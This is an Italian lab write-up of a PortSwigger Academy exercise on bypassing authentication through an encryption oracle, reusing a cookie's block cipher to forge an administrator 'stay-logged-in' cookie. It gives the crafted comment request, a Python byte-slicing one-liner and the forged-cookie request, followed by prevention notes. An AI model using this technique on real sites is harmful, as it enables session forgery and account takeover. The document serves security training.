# Lab 11 — Bypass autenticazione tramite oracle di cifratura

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/business-logic/11-authentication-bypass-via-encryption-oracle.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato (con walkthrough video) |
| **Livello** | Practitioner |
| **Tempo effettivo** | — |
| **Note sessione** | Risolto seguendo il video di Rana Khalil per mancanza di basi su cifratura a blocchi (AES/padding). Non riproducibile da solo e nessun ulteriore tempo investito visto il basso ROI verso VDP SaaS B2B/AI 2027. Portato comunque a casa il colpo d'occhio per riconoscere a occhio quando due informazioni diverse sono cifrate allo stesso modo. |
| **Strumento** | Burp Suite Community (`Repeater`, `Decoder`) + Python 3 |
| **Classe** | Encryption Oracle / Block Cipher Reuse (Business Logic) |

## Sintesi

Il sito usava la stessa chiave e la stessa cifratura a blocchi per il cookie
di login (`stay-logged-in`) e per quello dei messaggi (`notification`). Con
un'email costruita apposta nel form dei commenti si fa cifrare al sito
quello che si vuole, si tagliano i primi byte del prefisso fisso e si mette
il risultato in `stay-logged-in`.

Chiuso tramite il video walkthrough di Rana Khalil: al momento non ho le
basi di crittografia applicata per rifarlo in autonomia e scelgo di non
investirci altro tempo perché nei SaaS moderni è raro (sessioni server-side
opache, JWT firmati o AES-GCM). Mi porto comunque a casa il colpo d'occhio
per riconoscere quando due valori diversi sono cifrati allo stesso modo.

## Meccanismo e Attacco

* **Osservazione:** `notification` e `stay-logged-in` (dopo
  `URL-decode` e `Base64-decode`) sono entrambi opachi e multipli
  di 16 byte, senza firma di integrità. Il banner riflette il
  testo decifrato con prefisso fisso `Invalid email address: `
  (23 byte).
* **Setup:** `Intercept OFF`, login con `Stay logged in` attivo,
  invio commento con email non valida preceduta da 9 byte di
  padding (`xxxxxxxxx`) per allineare `administrator:<timestamp>`
  al confine dei 32 byte (2 blocchi da 16 byte).

```http
# 1. Oracle di cifratura (POST /post/comment -> Set-Cookie: notification)
POST /post/comment HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&postId=10&comment=test&name=test&email=xxxxxxxxxadministrator:<timestamp>

# 2. Taglio dei primi 32 byte grezzi (NON dalla stringa Base64)
# python3 -c 'import urllib.parse, base64;
# raw = base64.b64decode(urllib.parse.unquote("<notification-cookie>"));
# print(urllib.parse.quote(base64.b64encode(raw[32:]).decode(), safe=""))'

# 3. Swap sul cookie di autenticazione rimuovendo session
GET /my-account HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: stay-logged-in=<forged-stay-logged-in>
```

## Prevenzione e Note VDP

- **Prevenzione:** usare una cifratura autenticata (es. AES-GCM) o HMAC,
  chiavi diverse per funzioni diverse e, se si può, sessioni salvate sul
  server.
- **Nota VDP:** non perdere tempo su padding/taglio blocchi AES a mano; nei
  target reali controlla invece subito in `Decoder` se due token presi da
  funzioni diverse hanno lo stesso formato, e se sono solo codificati,
  cifrati o firmati.
